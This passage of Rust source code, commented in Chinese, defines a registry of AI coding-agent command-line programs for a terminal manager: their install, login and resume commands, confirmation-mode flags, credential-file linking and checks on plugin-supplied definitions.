//! 程序表：Kuai 认得的 AI 程序，每家一条（[`Spec`]）。要知道「这家怎么做」的地方都查这张表，不按
//! 程序名分支。
//!
//! 一条分三层：
//!
//! - 数据：名字、进程名、图标、安装更新登录的命令、内置预设、命令参数的写法、待查看的时长。
//! - 能力：有没有（`Option`）、能不能（`bool`），代码按它判断。
//! - 适配器：每家要写代码的部分（认会话号、钩子、额度、信任、模型列表、对话驱动），表里是枚举，
//!   代码在用到的地方按枚举分。
//!
//! 只认得进程名的（Aider、Goose 这些）也各占一条，只填名字和进程名。命令核对过的版本和出处见
//! `docs/design/terminal-presets/product-facts.md`。

use std::collections::{BTreeMap, BTreeSet};
use std::fmt;
use std::hash::{Hash, Hasher};
use std::ops::Deref;
use std::sync::RwLock;

use serde::{Deserialize, Deserializer, Serialize, Serializer};

use crate::i18n::{tr, tr_key};
use crate::offers::{Idle, Offer};
use crate::tf;

/// 一家程序。
#[derive(Debug)]
pub struct Spec {
    /// 协议、存盘、预设都用它：`claude`
    pub id: &'static str,
    /// 全名：`Claude Code`
    pub name: &'static str,
    /// 对话会话里的名字（Kuai 驱动的会话不叫「Claude Code」）
    pub short: &'static str,
    /// 进程名、命令名（小写，不带 `.exe`；Linux 上的 `comm` 最长 15 个字符）
    pub bins: &'static [&'static str],
    /// 标志：`assets/logos/<名字>.svg`，插件带来的照 [`logo_svg`]；None 的画通用的 AI 图标
    pub logo: Option<&'static str>,
    /// 插件带来的标志的 SVG；表里的是空的
    pub svg: &'static str,
    /// 标志的颜色；None 是文字的颜色（黑白的标志）
    pub hue: Option<u32>,
    /// 静默几分钟算待查看，设置里单列一项；None 归「其他 AI 程序」（[`OTHER_WAIT`]）
    pub wait: Option<u32>,
    pub setup: Setup,
    /// 内置预设；None 的不内置
    pub preset: Option<Builtin>,
    pub term: Term,
    /// 能开成对话；None 的只能开终端
    pub chat: Option<Chat>,
    /// 订阅额度怎么查
    pub quota: Option<Quota>,
    /// 第一次在一个目录里运行时问信任不信任，信任记在哪（替定时任务信任）
    pub trust: Option<Trust>,
    /// 读技能的目录
    pub skills: Option<Skills>,
    /// 读技能的全部几处（官方文档写明的）：头一处是只放给它的，后面的别家也读
    pub reads: &'static [Skills],
    /// 配置目录的环境变量（`CLAUDE_CONFIG_DIR`）：同一个程序、同一个配置目录是同一个登录
    pub config_env: Option<&'static str>,
    /// 没设 [`Self::config_env`] 时的配置目录，主目录下的这个（`.claude`）；没有这个变量的是 None
    pub config_dir: Option<&'static str>,
    /// 里面有其中一个文件的目录才算它的配置目录：列名字和 [`Self::config_dir`] 相近的目录时看
    pub config_files: &'static [&'static str],
    /// 另外几个指定目录的环境变量：记录另放在别处的（`PI_CODING_AGENT_SESSION_DIR`），配置、数据、状态各放一处的
    /// （OpenCode）。和 [`Self::config_env`] 一样设进终端、交给插件，不拿来分账号
    pub config_also: &'static [&'static str],
    /// 命令行的 `--settings` 里能设环境变量（Claude Code）：找配置目录先看它
    pub settings: bool,
    /// 程序自己开的工作树放在哪（路径里含这一段，`/` 分隔）
    pub worktrees: Option<&'static str>,
}

/// 「其他 AI 程序」静默几分钟算待查看（[`Spec::wait`] 是 None 的）。
pub const OTHER_WAIT: u32 = 2;

/// 各家干活时屏幕底部的字（[`Term::busy`]）：屏幕上分不出是哪家时都认。
pub fn busy_hints() -> Vec<&'static str> {
    let extra = registry().extra.clone();
    let mut hints: Vec<_> = (SPECS.iter().chain(extra))
        .flat_map(|spec| spec.term.busy.iter().copied())
        .collect();
    hints.sort_unstable();
    hints.dedup();
    hints
}

/// 终端答不了程序问的「认不认」时，要设的环境变量（[`Term::tell`]）。
pub fn tells() -> impl Iterator<Item = (&'static str, &'static str)> {
    SPECS.iter().filter_map(|spec| spec.term.tell)
}

/// AI 程序运行的命令，环境里带着其中一个：表里各家的（[`Term::command_vars`]），和好几家都设的 `AI_AGENT`（插件
/// 支持的程序照它）。
pub fn command_vars() -> Vec<&'static str> {
    let own = SPECS.iter().flat_map(|spec| spec.term.command_vars);
    own.copied().chain(["AI_AGENT"]).collect()
}

/// 这一行是 AI 程序的回答、调用的工具：以某家的 [`Term::reply`] 开头。
pub fn is_reply(text: &str) -> bool {
    let Some(first) = text.chars().next() else {
        return false;
    };
    let opens = |spec: &Spec| spec.term.reply == Some(first);
    SPECS.iter().any(opens) || registry().extra.iter().any(|spec| opens(spec))
}

/// 安装、更新、登录。
#[derive(Debug, Default)]
pub struct Setup {
    pub install: Option<Install>,
    /// npm 上的包：查最新的版本
    pub npm: Option<&'static str>,
    pub update: Option<&'static str>,
    /// 在终端里登录的命令
    pub login: Option<&'static str>,
    /// 查登录状态；有的列进「管理此主机 → AI 程序」
    pub status: Option<Status>,
    /// 不写日志的参数，查版本、额度时加（agy 每次运行都写一份日志）：后面跟 `NUL` 或 `/dev/null`
    pub no_log: Option<&'static str>,
    /// 只问一句（额度、模型、登录状态）时不加载 MCP、插件的办法。程序自己有这样的开关的不用填
    pub bare: Option<Bare>,
    /// Windows 上官方安装脚本装到用户目录下的这里，却不加进 PATH（`.local/bin`）
    pub user_bin: Option<&'static str>,
}

/// 给程序一个空的配置目录，它就没有 MCP、插件可加载（[`Setup::bare`]）。
#[derive(Debug)]
pub struct Bare {
    /// 指定配置目录的参数
    pub dir: &'static str,
    /// 指定设置文件的参数：设置照用原来的
    pub settings: &'static str,
    /// 平时的配置目录，在主目录下
    pub home: &'static str,
    /// 配置目录里的设置文件
    pub settings_file: &'static str,
    /// 配置目录里存登录的文件（系统没有凭据库时才有）；换过名字的都写上
    pub login_files: &'static [&'static str],
}

impl Bare {
    /// 把平时的配置目录 `real` 里存登录的文件链到 `own` 里（没有的去掉）。先链成别的名字再换过去：同时在问的
    /// 那个一直读得到。Windows 上建符号链接要管理员或开发者模式，不链（登录一般在凭据管理器里）。
    pub fn link_login(&self, real: &std::path::Path, own: &std::path::Path) -> std::io::Result<()> {
        let mut files = self.login_files.iter();
        files.try_for_each(|file| link(&real.join(file), own.join(file)))
    }
}

fn link(real: &std::path::Path, link: std::path::PathBuf) -> std::io::Result<()> {
    std::fs::create_dir_all(link.parent().unwrap_or(&link))?;
    #[cfg(unix)]
    if real.is_file() {
        let fresh = link.with_extension(format!("{:?}", std::thread::current().id()));
        let _ = std::fs::remove_file(&fresh);
        std::os::unix::fs::symlink(real, &fresh)?;
        return std::fs::rename(&fresh, &link);
    }
    let _ = real;
    match std::fs::remove_file(&link) {
        Err(err) if err.kind() != std::io::ErrorKind::NotFound => Err(err),
        _ => Ok(()),
    }
}

/// 安装的命令。
#[derive(Debug)]
pub struct Install {
    /// Linux、macOS
    pub unix: &'static str,
    pub windows: &'static str,
    /// 要 Node.js 和 npm
    pub node: bool,
}

/// 查登录状态的办法（kuaid 的 `programs.rs`）。
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Status {
    /// `claude auth status --json` 的 `loggedIn`
    Claude,
    /// `codex login status` 的输出
    Codex,
    /// `opencode auth list` 有没有存着的
    OpenCode,
    /// `agy usage --json` 成不成
    Agy,
    /// `pi --list-models` 列不列得出
    Pi,
}

/// 内置预设。
#[derive(Debug)]
pub struct Builtin {
    pub command: &'static str,
    /// 继续上次的对话
    pub resume: &'static str,
}

/// 在终端里运行时。
#[derive(Debug, Default)]
pub struct Term {
    /// 按会话号继续（归档的「继续」、休眠的终端恢复、定时任务的「继续对话」）
    pub resume: Option<Resume>,
    /// 认出终端里的会话号
    pub finder: Option<Finder>,
    /// 开着的对话各占一把锁
    pub locks: Option<Locks>,
    /// 状态钩子
    pub hooks: Option<Hooks>,
    /// 在干活时屏幕底部的字（不分大小写）
    pub busy: &'static [&'static str],
    /// 回答那一段开头的符号（定时任务的「最后一行」先找回答）
    pub reply: Option<char>,
    /// 标题前面表示在干活还是闲着的符号
    pub title_marks: &'static [char],
    /// 同上，一段范围（Codex 转圈的盲文点阵）
    pub title_range: Option<(char, char)>,
    /// 标题前面表示在等人的一段（Codex 的一闪一闪，两种写法）
    pub title_alerts: &'static [&'static str],
    /// 标题前面表示是哪个程序的（OpenCode 的「OC | 会话名」）
    pub title_tag: Option<&'static str>,
    /// 标题里会话名前面写着的程序名，和后面接着目录名的分隔（没写目录名的是空的）：`Antigravity CLI · 会话名`，
    /// `π - 会话名 - 目录名`。后一种没起名的只有目录名
    pub title_frame: Option<(&'static str, &'static str)>,
    /// 命令参数的写法（定时任务、新建会话选模型）
    pub args: Option<Args>,
    /// 用代理时要连自己起的服务（OpenCode 的 `--standalone`）
    pub server: Option<Server>,
    /// 它的后台服务的子命令（`opencode serve`、`agy server run`）：第一个用到的起，几个终端连着同一个
    pub service: &'static [&'static str],
    /// 它运行命令时加在环境里的变量：Linux 上关闭会话时，照它分清后台命令是 AI 起的还是人敲的（见
    /// [`command_vars`]）。核对过的：Claude Code 2.1.358、Codex 0.179.0、OpenCode 2.5.1、pi 1.12.0
    pub command_vars: &'static [&'static str],
    /// 往终端报状态（[`crate::term_status`]）的：终端认、却答不了它问的，设上这个环境变量照样报
    pub tell: Option<(&'static str, &'static str)>,
    /// Windows 上收不到粘贴标记、照按键来得快不快认粘贴的（Codex）：几行的话，行与行之间按这个键（见
    /// [`crate::keys::type_pastes`]）。它没认出是粘贴时，回车会当成发送，换行符（到它那里是 Ctrl+回车）会丢
    pub newline: Option<&'static str>,
    /// 单独贴进去的一个图片路径，它换成附件、模型看得到图；和别的字一起贴的是一行路径，要模型自己去读
    pub attach: bool,
    /// 说给 AI 的话以 `!` 开头时前面垫的，见 [`crate::keys::said`]
    pub veil: &'static str,
}

/// 按会话号继续的写法。
#[derive(Debug)]
pub struct Resume {
    pub place: Place,
    /// 原来的「继续」参数：不带值的
    pub flags: &'static [&'static str],
    /// 带一个值的
    pub valued: &'static [&'static str],
    /// 值可以不写的（会话号）
    pub optional: &'static [&'static str],
    /// 子命令（`codex resume [会话号 | --last]`、`codex fork …`）
    pub subcommands: &'static [&'static str],
}

/// 会话号加在哪。
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Place {
    /// 命令后面加 `<参数> <会话号>`
    Flag(&'static str),
    /// 程序那个词后面加 `<子命令> <会话号>`，原来的参数跟在后面
    Subcommand(&'static str),
}

/// 认出终端里的会话号（kuaid 的 `archive.rs`、`resume.rs`）。
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Finder {
    /// `~/.claude/sessions/<进程号>.json`
    Claude,
    /// `~/.codex/sessions/` 的会话记录
    Codex,
    /// `opencode session list`
    OpenCode,
    /// 启动日志
    Agy,
}

/// 程序给开着的对话各占一把锁：`<配置目录>/<dir>/<会话号>.lock`，关了就删（kuaid 的 `term/holds.rs`）。
#[derive(Debug, Clone, Copy)]
pub struct Locks {
    pub dir: &'static str,
    /// 命令行里有这个词的，是几个终端共用的后台服务：它占着的看不出是哪个终端开的
    pub server: &'static str,
}

/// 状态钩子（kuaid 的 `hooks.rs`）。
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Hooks {
    /// `--settings` 带上 hooks：报开始、等确认、做完
    Claude,
    /// `-c notify=[…]`：只报做完
    Codex,
}

/// 命令参数的写法。
#[derive(Debug)]
pub struct Args {
    /// 「需要确认时」只读、自动接受修改、自动处理、全部跳过的参数；None 是没有这一种
    pub confirm: [Option<&'static str>; 4],
    /// 这几种和别家做法不一样的，选项下面的说明（译文的键）
    pub confirm_notes: [Option<&'static str>; 4],
    /// 决定确认方式的别的参数（写法同 `confirm`）：预设的命令里写着的，换一种时一起去掉
    pub confirm_more: &'static [&'static str],
    /// 这几种在对话里是哪种权限模式（编号同 [`crate::agent::Mode::id`]）；没有对应的是 None
    pub confirm_modes: [Option<&'static str>; 4],
    /// root 上不能全部跳过（一启动就报错退出）
    pub no_root_skip: bool,
    pub model: ModelArg,
    /// 思考深度写在模型名末尾（`gemini-4-hydrogen-high`），这样的模型不再单加深度
    pub effort_in_name: bool,
    pub prompt: PromptArg,
    /// 后面能跟几个值的参数（`--add-dir 甲 乙`）
    pub many: &'static [&'static str],
    /// kuaid 替人输入时多加的（界面上「将运行」不写）
    pub typed: &'static str,
    /// 模型列表
    pub models: Models,
    /// 常用的几个模型（主机没连着时只列它们）
    pub common: &'static [&'static str],
}

/// [`Args::confirm_modes`] 平常的对法。
const CONFIRM_MODES: [Option<&str>; 4] = [Some("plan"), Some("edits"), Some("auto"), Some("full")];

/// 模型、思考深度的参数。
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum ModelArg {
    /// `<model> 模型`、思考深度见 [`EffortArg`]
    Flags {
        model: &'static str,
        effort: EffortArg,
    },
    /// 交互界面选不了模型：`<程序> run -m 模型#深度`，运行结束即退出（OpenCode）
    Run,
}

/// 思考深度的参数。
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum EffortArg {
    /// `--effort 深度`
    Flag(&'static str),
    /// `-c 键=深度`
    Config(&'static str),
}

/// 第一条消息怎么交给程序。
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum PromptArg {
    /// `-- 提示词`
    Dashes,
    /// `--prompt=提示词`
    Equals(&'static str),
    /// `-i 提示词`（前面补空格，免得以 `-` 开头的被当成参数）
    Flag(&'static str),
}

/// 模型列表从哪来。
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Models {
    /// 客户端内置的别名（[`crate::task_text::claude_aliases`]），不去主机上问
    ClaudeAliases,
    /// `~/.codex/models_cache.json`
    CodexCache,
    /// `opencode models`：一行一个 `提供方/模型`
    OpenCode,
    /// `agy models`：一行一个 `名字<Tab>显示名`
    Agy,
    /// 问做这家的插件（`caps`）
    Plugin,
}

impl Models {
    /// 模型写成 `提供方/模型`、按名字排：按提供方分组，排在前面的不当常用的补。
    pub fn by_provider(self) -> bool {
        self == Models::OpenCode
    }
}

/// 连哪个服务的参数（OpenCode）。
#[derive(Debug)]
pub struct Server {
    /// 自己起一个服务
    pub standalone: &'static str,
    /// 连已有的服务，后面跟地址
    pub url: &'static str,
    /// 不连服务的子命令：不加 [`Self::standalone`]
    pub skip: &'static [&'static str],
}

/// 能开成对话：这家有 agent 实现（`plugins/`），终端里的原生程序连着对话。
#[derive(Debug)]
pub struct Chat {
    /// 开会话没选模式时先用的几种（程序报的里面有的话），没有再用程序报的默认
    pub modes: &'static [&'static str],
    /// 模式的说明，照这家自己的客户端（译文的键）；没列的用通用的
    pub mode_notes: &'static [(&'static str, &'static str)],
    /// 在运行环境（`[[runner]]`，如容器）里也能开成对话。要连主机上的服务的不行，只能在终端里用
    pub inside: bool,
}

/// 订阅额度怎么查（kuaid 的 `quota.rs`）。
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash)]
pub enum Quota {
    /// 控制请求 `get_usage`，按组织合并
    Claude,
    /// `account/rateLimits/read`，按账号合并
    Codex,
    /// `agy usage --json`
    Agy,
}

/// 信任记在哪（kuaid 的 `trust.rs`）。
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash)]
pub enum Trust {
    /// `~/.claude.json` 的 `projects["<路径>"].hasTrustDialogAccepted`
    Claude,
    /// `~/.codex/config.toml` 的 `[projects.'<路径>'] trust_level`
    Codex,
    /// `~/.gemini/antigravity-cli/settings.json` 的 `trustedWorkspaces`
    Agy,
    /// `~/.pi/agent/trust.json`：`{"<路径>": true}`
    Pi,
}

/// 读技能的目录。
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Skills {
    /// 配置目录（[`Spec::config_env`]，没设的是主目录下的这个）下的 `skills`
    Config(&'static str),
    /// 主目录下的这个
    Home(&'static str),
}

/// 一家程序：表里一条的引用。比较、哈希、存盘都按 [`Spec::id`]。
#[derive(Clone, Copy)]
pub struct Program(&'static Spec);

impl Program {
    /// Claude Code
    pub const CLAUDE: Program = Program(&SPECS[0]);
    /// Codex
    pub const CODEX: Program = Program(&SPECS[1]);
    /// OpenCode
    pub const OPENCODE: Program = Program(&SPECS[2]);
    /// Antigravity CLI
    pub const AGY: Program = Program(&SPECS[3]);
    /// pi
    pub const PI: Program = Program(&SPECS[4]);
    /// 表里没有的程序（更新的 kuaid 报来的、不认得的编号读成它）
    pub const OTHER: Program = Program(&SPECS[SPECS.len() - 1]);

    /// 表里的全部，按这个先后；插件带来的、现在有主机报着的（[`hosted`]）排在 [`Program::OTHER`] 前面。
    pub fn all() -> impl Iterator<Item = Program> {
        let (table, other) = SPECS.split_at(SPECS.len() - 1);
        let extra: Vec<_> = registry().live().collect();
        (table.iter()).chain(extra).chain(other).map(Program)
    }

    /// 主机 `host`（它的标识；kuaid 自己用空的）上的全部：表里的，加上那台的插件带来的。
    pub fn all_on(host: &str) -> impl Iterator<Item = Program> {
        let (table, other) = SPECS.split_at(SPECS.len() - 1);
        let extra = registry().defined.get(host).cloned().unwrap_or_default();
        (table.iter()).chain(extra).chain(other).map(Program)
    }

    /// 这家在主机 `host` 上的定义：要到那台上执行的（安装的命令、参数怎么写）照它，别的主机上的插件写的
    /// 不算。那台没有这家的是 None。
    pub fn on(self, host: &str) -> Option<Program> {
        Program::all_on(host).find(|program| *program == self)
    }

    /// 能开成对话：编进来的那几家（表里写着 [`Spec::chat`]），或者连着的哪台主机报的（有插件做它的会话组，
    /// 见 [`hosted`]）。在某一台上能不能开看 [`Self::talks_on`]。
    pub fn talks(self) -> bool {
        self.chat.is_some() || (registry().chats.values()).any(|ids| ids.contains(self.id))
    }

    /// 在主机 `host` 上能开成对话。
    pub fn talks_on(self, host: &str) -> bool {
        let chats = &registry().chats;
        self.chat.is_some() || chats.get(host).is_some_and(|ids| ids.contains(self.id))
    }

    /// 主机 `host`（它的标识）上查得了订阅额度：程序表里写着怎么查（[`Spec::quota`]），或者那台主机上有
    /// 插件做它的额度组。
    pub fn metered(self, host: &str) -> bool {
        let quotas = &registry().quotas;
        self.quota.is_some() || quotas.get(host).is_some_and(|ids| ids.contains(self.id))
    }

    /// 在程序表里，不是插件带来的。
    pub fn in_table(id: &str) -> bool {
        SPECS.iter().any(|spec| spec.id == id)
    }

    /// 编号是 `id` 的：带来它的插件停用、卸掉了也认得，会话、归档里还写着它的名字。
    pub fn by_id(id: &str) -> Option<Program> {
        let id = moved(id);
        let named = |spec: &&'static Spec| spec.id == id;
        (SPECS.iter().find(named))
            .or_else(|| registry().extra.iter().copied().find(named))
            .map(Program)
    }

    /// 进程名、命令名是 `name` 的：去掉目录和 `.exe` 这类后缀、不分大小写（[`crate::task::program_name`]）。
    pub fn by_bin(name: &str) -> Option<Program> {
        let name = crate::task::program_name(name.trim());
        match name.is_empty() {
            true => None,
            false => Program::all().find(|program| program.bins.contains(&name.as_str())),
        }
    }

    /// 命令运行的是哪家：前面指定了的（[`crate::task::PROGRAM_ENV`]）照指定的；没指定的看程序那个词
    /// （跳过前面的环境变量），见 [`Self::by_bin`]。
    pub fn of_command(command: &str) -> Option<Program> {
        match crate::task::marked_program(command) {
            Some(marked) => marked,
            None => Program::by_bin(crate::task::program_word(command)?),
        }
    }

    /// 几个进程名里头一个认得的。
    pub fn of_names<'a>(names: impl IntoIterator<Item = &'a str>) -> Option<Program> {
        names.into_iter().find_map(Program::by_bin)
    }

    pub fn spec(self) -> &'static Spec {
        self.0
    }

    /// 指定目录的环境变量：配置目录的那个，和 [`Spec::config_also`]。
    pub fn config_vars(self) -> impl Iterator<Item = &'static str> {
        (self.config_env.into_iter()).chain(self.config_also.iter().copied())
    }

    /// 平时运行的命令名。
    pub fn bin(self) -> &'static str {
        self.bins.first().copied().unwrap_or("")
    }

    /// 对话里的名字。
    pub fn label(self) -> &'static str {
        self.short
    }

    /// 静默多久算待查看（默认）。
    pub fn wait_minutes(self) -> u32 {
        self.wait.unwrap_or(OTHER_WAIT)
    }

    /// 「需要确认时」这一种的参数：`confirm` 的编号同 [`crate::task::Confirm::CHOICES`]。
    pub fn confirm_arg(self, index: usize) -> Option<&'static str> {
        self.term
            .args
            .as_ref()?
            .confirm
            .get(index)
            .copied()
            .flatten()
    }

    /// 模式 `id` 的说明（译文的键）；这家没写的是 None。
    pub fn mode_note(self, id: &str) -> Option<&'static str> {
        let chat = self.chat.as_ref()?;
        (chat.mode_notes.iter())
            .find(|(mode, _)| *mode == id)
            .map(|(_, note)| *note)
    }
}

impl Deref for Program {
    type Target = Spec;

    fn deref(&self) -> &Spec {
        self.0
    }
}

impl PartialEq for Program {
    fn eq(&self, other: &Self) -> bool {
        self.0.id == other.0.id
    }
}

impl Eq for Program {}

impl Hash for Program {
    fn hash<H: Hasher>(&self, state: &mut H) {
        self.0.id.hash(state);
    }
}

impl PartialOrd for Program {
    fn partial_cmp(&self, other: &Self) -> Option<std::cmp::Ordering> {
        Some(self.cmp(other))
    }
}

impl Ord for Program {
    fn cmp(&self, other: &Self) -> std::cmp::Ordering {
        self.0.id.cmp(other.0.id)
    }
}

impl Default for Program {
    fn default() -> Self {
        Program::CLAUDE
    }
}

impl fmt::Debug for Program {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.write_str(self.0.id)
    }
}

impl fmt::Display for Program {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.write_str(self.0.id)
    }
}

impl Serialize for Program {
    fn serialize<S: Serializer>(&self, serializer: S) -> Result<S::Ok, S::Error> {
        serializer.serialize_str(self.0.id)
    }
}

/// 换过地方的编号：插件带来的进了程序表，表里的改由插件带来。存着的照新的认。
const MOVED: [(&str, &str); 5] = [
    ("pi-agent/pi", "pi"),
    ("codebuddy", "codebuddy-agent/codebuddy"),
    ("qwen", "qwen-agent/qwen"),
    ("kimi", "kimi-agent/kimi"),
    ("copilot", "copilot-agent/copilot"),
];

/// 编号 `id` 现在叫什么。
pub fn moved(id: &str) -> &str {
    let found = MOVED.iter().find(|(old, _)| *old == id);
    found.map_or(id, |(_, now)| now)
}

// ---------- 主机上另有的 ----------

/// 插件带来的一家程序（程序表里没有的）。
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct Defined {
    /// `<插件名>/<程序名>`
    pub id: String,
    pub name: String,
    /// 进程名、命令名
    #[serde(default)]
    pub bins: Vec<String>,
    /// 标志的 SVG，单色
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub icon: String,
    /// 标志的颜色（`#6950ef`）；没写的用文字的颜色
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub color: String,
    /// 静默几分钟算待查看
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub wait: Option<u32>,
    /// 怎么按会话号继续；没写的接不上（不能休眠，归档的不能「继续」）
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub resume: Option<ResumeDef>,
    /// 怎么安装、更新、登录（「管理此主机 → AI 程序」的按钮）
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub setup: Option<SetupDef>,
    /// 命令参数的写法；没写的开成终端时不能选模型，也不能用在定时任务里
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub args: Option<ArgsDef>,
    /// 配置目录；没写的只有一套配置，预设里不能填「配置目录」
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub config: Option<ConfigDef>,
    /// 见 [`Term::busy`]
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub busy: Vec<String>,
    /// 见 [`Term::reply`]：一个字
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub reply: String,
    /// 见 [`Term::newline`]
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub newline: String,
    /// 见 [`Term::attach`]
    #[serde(default, skip_serializing_if = "std::ops::Not::not")]
    pub attach: bool,
}

/// 插件带来的程序的配置目录（清单 `[program]` 的 `config`，同程序表的 [`Spec::config_env`]、
/// [`Spec::config_dir`]）：几套配置、几个账号各用各的目录。
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct ConfigDef {
    /// 指定配置目录的环境变量（`PI_CODING_AGENT_DIR`）
    pub env: String,
    /// 没设它时的配置目录，主目录下的这个（`.pi/agent`）
    pub dir: String,
    /// 配置目录里的文件，见 [`Spec::config_files`]；没写的不列别的目录
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub files: Vec<String>,
    /// 另外几个指定目录的环境变量，见 [`Spec::config_also`]
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub also: Vec<String>,
}

impl ConfigDef {
    /// 写得对不对：`env`、`also` 是变量名，`dir` 是主目录下的一个目录，`files` 是它里面的。
    pub fn check(&self) -> Result<(), String> {
        let name = |text: &str| {
            !text.is_empty()
                && !text.starts_with(|c: char| c.is_ascii_digit())
                && text.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'_')
        };
        if !name(&self.env) {
            return Err(tf!(
                "config 的 {key} 应为环境变量名：{text}",
                key = "env",
                text = self.env
            ));
        }
        if let Some(bad) = self.also.iter().find(|one| !name(one)) {
            return Err(tf!(
                "config 的 {key} 应为环境变量名：{text}",
                key = "also",
                text = bad
            ));
        }
        let inside = |path: &str| {
            !path.starts_with('~')
                && !path.contains(['\\', ':'])
                && (path.split('/')).all(|part| !matches!(part, "" | "." | ".."))
        };
        if !inside(&self.dir) {
            return Err(tf!(
                "config 的 dir 应为主目录下的目录，如 .pi/agent：{dir}",
                dir = self.dir
            ));
        }
        if let Some(bad) = self.files.iter().find(|file| !inside(file)) {
            return Err(tf!(
                "config 的 files 应为配置目录中的文件，如 settings.json：{file}",
                file = bad
            ));
        }
        Ok(())
    }
}

/// 插件带来的程序的命令参数（清单 `[program]` 的 `args`，同程序表的 [`Args`]）：开成终端时选模型、定时
/// 任务拼命令用。
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct ArgsDef {
    /// 指定模型的参数（`--model`）
    pub model: String,
    /// 指定思考深度的参数（`--thinking`）；程序没有的不写，选了也不加
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub effort: String,
    /// 第一条消息前面的参数。不写：跟在 `--` 后面；以等号结尾的（`--prompt=`）用等号连着；别的（`-i`）
    /// 后面跟
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub prompt: String,
    /// 「需要确认时」四种各加什么参数；程序没有的不写（界面上灰着）
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub read_only: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub accept_edits: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub auto: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub skip_all: String,
    /// 决定确认方式的别的参数，见 [`Args::confirm_more`]
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub drop: Vec<String>,
}

impl ArgsDef {
    /// 写得对不对：`model` 要有，都是平常的参数。
    pub fn check(&self) -> Result<(), String> {
        if !self.model.trim().starts_with('-') {
            return Err(tr("args 的 model 应为指定模型的参数，如 --model").to_string());
        }
        plain("args", &[&self.model, &self.effort, &self.prompt])?;
        plain("args", &self.confirm())?;
        plain(
            "args",
            &self.drop.iter().map(|one| &**one).collect::<Vec<_>>(),
        )
    }

    /// 四种「需要确认时」的参数，照 [`crate::task::Confirm::CHOICES`] 的次序。
    fn confirm(&self) -> [&str; 4] {
        [
            &self.read_only,
            &self.accept_edits,
            &self.auto,
            &self.skip_all,
        ]
        .map(|text| text.trim())
    }
}

/// 插件带来的程序怎么安装、更新、登录（清单 `[program]` 的 `setup`，同程序表的 [`Setup`]）。
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct SetupDef {
    /// npm 上的包：查最新的版本；没写 `install`、`update` 的照它装、更新
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub npm: String,
    /// 安装的命令
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub install: String,
    /// Windows 上的；不写和 `install` 一样
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub install_windows: String,
    /// 更新的命令
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub update: String,
    /// 在终端里登录的命令
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub login: String,
}

impl SetupDef {
    /// 写进程序表的样子：没写安装、更新的命令的照 npm 的包名。
    fn kept(&self) -> Setup {
        let keep = |text: &str| -> &'static str { Box::leak(text.to_string().into_boxed_str()) };
        let given = |text: &str| Some(text.trim()).filter(|text| !text.is_empty()).map(keep);
        let npm = given(&self.npm);
        let by_npm = |tail: &str| npm.map(|npm| keep(&format!("npm install -g {npm}{tail}")));
        let unix = given(&self.install).or_else(|| by_npm(""));
        let windows = given(&self.install_windows).or(unix);
        Setup {
            install: unix
                .or(windows)
                .zip(windows)
                .map(|(unix, windows)| Install {
                    unix,
                    windows,
                    node: unix.starts_with("npm "),
                }),
            npm,
            update: given(&self.update).or_else(|| by_npm("@latest")),
            login: given(&self.login),
            ..NO_SETUP
        }
    }
}

/// 插件带来的程序怎么按会话号继续（清单 `[program]` 的 `resume`，同程序表的 [`Resume`]）。`flag`、
/// `subcommand` 写一个；都不写、只写 `last` 的，只能接着上一次的，不能指定会话。
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct ResumeDef {
    /// 命令后面加 `<flag> <会话号>`
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub flag: String,
    /// 程序那个词后面加 `<subcommand> <会话号>`，原来的参数跟在后面
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub subcommand: String,
    /// 平时的命令里要先去掉的「继续」参数：不带值的（`-c`、`--continue`）
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub drop: Vec<String>,
    /// 带一个值的（`--session <会话号>`）
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub drop_valued: Vec<String>,
    /// 值可以不写的（`--resume [会话号]`）
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub drop_optional: Vec<String>,
